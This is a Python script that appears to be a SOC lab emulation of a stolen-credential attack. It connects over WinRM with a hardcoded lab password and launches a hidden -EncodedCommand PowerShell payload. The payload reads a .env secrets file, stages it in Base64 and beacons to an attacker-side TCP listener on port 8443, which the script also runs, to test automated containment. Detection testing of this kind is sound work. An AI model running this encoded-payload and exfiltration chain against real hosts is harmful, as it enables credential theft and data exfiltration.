"""
simulate_lotl.py
----------------
Scenario 3: 1Password CI/CD & Rackspace Spot — Stolen-Token LotL Encoded PowerShell Secret Hunter
MITRE ATT&CK: T1078 (Valid Accounts) + T1059.001 (Encoded PowerShell) + T1552.001 (Credentials in Files) + T1041 (Exfil)

Emulates an adversary authenticating over WinRM using valid hijacked credentials (`ops_dev`)
and running a hidden Base64-encoded PowerShell snippet (`-NoP -W Hidden -EncodedCommand`) that reads
`C:\\soclab\\secrets\\.env`, stages `C:\\soclab\\staging\\exfil_tokens.b64`, and beacons exfil chunks
to TCP port 8443 until terminated/locked out/blocked by the Autonomous SOC Agent.
"""

import os
import re
import sys
import time
import base64
import socket
import threading
import subprocess
import winrm

VICTIM_MAC = "08-00-27-ab-ac-6d"
FALLBACK_IP = os.getenv("WIN_VICTIM_IP", "192.168.8.29")
OPS_USER = os.getenv("OPS_DEV_USER", "ops_dev")
OPS_PASS = os.getenv("OPS_DEV_PASS", "S0cR3dT3am!26")
EXFIL_PORT = 8443


def discover_victim_ip() -> str:
    if len(sys.argv) > 1 and sys.argv[1].strip():
        return sys.argv[1].strip()
    try:
        arp_out = subprocess.check_output("arp -a", shell=True, text=True, timeout=5)
        match = re.search(rf"(?m)^\s*(192\.168\.\d+\.\d+)\s+{re.escape(VICTIM_MAC)}", arp_out, re.IGNORECASE)
        if match:
            return match.group(1)
    except Exception:
        pass
    return FALLBACK_IP


def discover_attacker_ip(victim_ip: str) -> str:
    prefix = ".".join(victim_ip.split(".")[:3]) + "."
    try:
        _, _, addrs = socket.gethostbyname_ex(socket.gethostname())
        for ip in addrs:
            if ip.startswith(prefix):
                return ip
        for ip in addrs:
            if not ip.startswith("127.") and not ip.startswith("169.254."):
                return ip
    except Exception:
        pass
    return "192.168.8.28"


def exfil_listener(bind_ip: str, stop_event: threading.Event, stats: dict) -> None:
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(1.0)
    srv.bind(("0.0.0.0", EXFIL_PORT))
    srv.listen(5)
    print(f"[*] Mock Exfiltration Collector active on {bind_ip}:{EXFIL_PORT} (waiting for stolen secrets)...", flush=True)

    while not stop_event.is_set():
        try:
            conn, addr = srv.accept()
            data = conn.recv(2048).decode(errors="ignore").strip()
            conn.close()
            if data:
                stats["count"] += 1
                stats["last_seen"] = time.time()
                print(f"[EXFIL CHUNK #{stats['count']}] From {addr[0]} -> {data[:120]}", flush=True)
        except socket.timeout:
            continue
        except Exception as exc:
            print(f"[!] Exfil Collector note: {exc}", flush=True)
            break
    srv.close()


def run_lotl_via_winrm(victim_ip: str, attacker_ip: str, state: dict) -> None:
    inner_ps = (
        f"# LotL_Secret_Hunter\n"
        f"$ip = '{attacker_ip}'; $port = {EXFIL_PORT}; "
        f"$sec = if (Test-Path 'C:\\soclab\\secrets\\.env') {{ Get-Content 'C:\\soclab\\secrets\\.env' -Raw }} else {{ 'OPENAI_KEY=sk-demo-lab' }}; "
        f"$b64 = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($sec)); "
        f"New-Item -ItemType Directory -Force -Path 'C:\\soclab\\staging' | Out-Null; "
        f"[IO.File]::WriteAllText('C:\\soclab\\staging\\exfil_tokens.b64', $b64); "
        f"for ($i = 0; $i -lt 45; $i++) {{ "
        f"  try {{ $c = New-Object Net.Sockets.TcpClient($ip, $port); $w = New-Object IO.StreamWriter($c.GetStream()); "
        f"    $w.WriteLine(('EXFIL_TOKENS|USER=' + $env:USERNAME + '|PID=' + $PID + '|B64_LEN=' + $b64.Length)); $w.Flush(); $c.Close() }} catch {{}}; "
        f"  Start-Sleep -Seconds 2 "
        f"}}"
    )
    enc = base64.b64encode(inner_ps.encode("utf-16le")).decode("ascii")
    wrapper_ps = (
        f"$p = Start-Process -FilePath powershell.exe "
        f"-ArgumentList '-NoP -W Hidden -EncodedCommand {enc}' "
        f"-WindowStyle Hidden -PassThru; "
        f"Write-Output ('SPAWNED_LOTL_PID=' + $p.Id); "
        f"$p.WaitForExit(); "
        f"Write-Output ('LOTL_EXIT=' + $p.ExitCode)"
    )
    try:
        sess = winrm.Session(
            victim_ip,
            auth=(OPS_USER, OPS_PASS),
            transport="ntlm",
            read_timeout_sec=110,
            operation_timeout_sec=100,
        )
        res = sess.run_ps(wrapper_ps)
        out = res.std_out.decode(errors="ignore").strip()
        if out:
            for line in out.splitlines():
                print(f"[+] Victim LotL Shell: {line}", flush=True)
        state["done"] = True
    except Exception as exc:
        print(f"[!] WinRM ops_dev session ended: {exc}", flush=True)
        state["done"] = True


def main() -> None:
    victim_ip = discover_victim_ip()
    attacker_ip = discover_attacker_ip(victim_ip)

    print("=" * 68, flush=True)
    print("  SCENARIO 3: 1Password / Rackspace Spot LotL PowerShell Hunter", flush=True)
    print(f"  Compromised Token: {OPS_USER} -> win-victim-01 ({victim_ip}) -> Exfil ({attacker_ip}:{EXFIL_PORT})", flush=True)
    print("=" * 68, flush=True)

    stop_event = threading.Event()
    stats = {"count": 0, "last_seen": 0.0}
    srv_t = threading.Thread(target=exfil_listener, args=(attacker_ip, stop_event, stats), daemon=True)
    srv_t.start()
    time.sleep(0.5)

    print(f"[*] Authenticating via WinRM with stolen credentials '{OPS_USER}' & launching hidden -EncodedCommand...", flush=True)
    winrm_state = {"done": False}
    atk_t = threading.Thread(target=run_lotl_via_winrm, args=(victim_ip, attacker_ip, winrm_state), daemon=True)
    atk_t.start()

    print("[*] Monitoring exfil channel (up to 45s) for Autonomous SOC Containment...", flush=True)
    start = time.time()
    severed = False
    while time.time() - start < 45:
        if stats["count"] >= 2 and (time.time() - stats["last_seen"] > 6.0):
            print("\n[!] EXFIL STREAM SEVERED! Autonomous SOC Agent terminated PowerShell / disabled ops_dev / blocked exfil IP!", flush=True)
            severed = True
            break
        if winrm_state["done"] and stats["count"] >= 1 and (time.time() - stats["last_seen"] > 3.5):
            print("\n[!] LOTL SHELL KILLED & EXFIL HALTED! Autonomous SOC Containment succeeded!", flush=True)
            severed = True
            break
        time.sleep(1.0)

    if not severed:
        print("\n[*] Monitoring window ended.", flush=True)
    stop_event.set()
    srv_t.join(timeout=2)


if __name__ == "__main__":
    main()
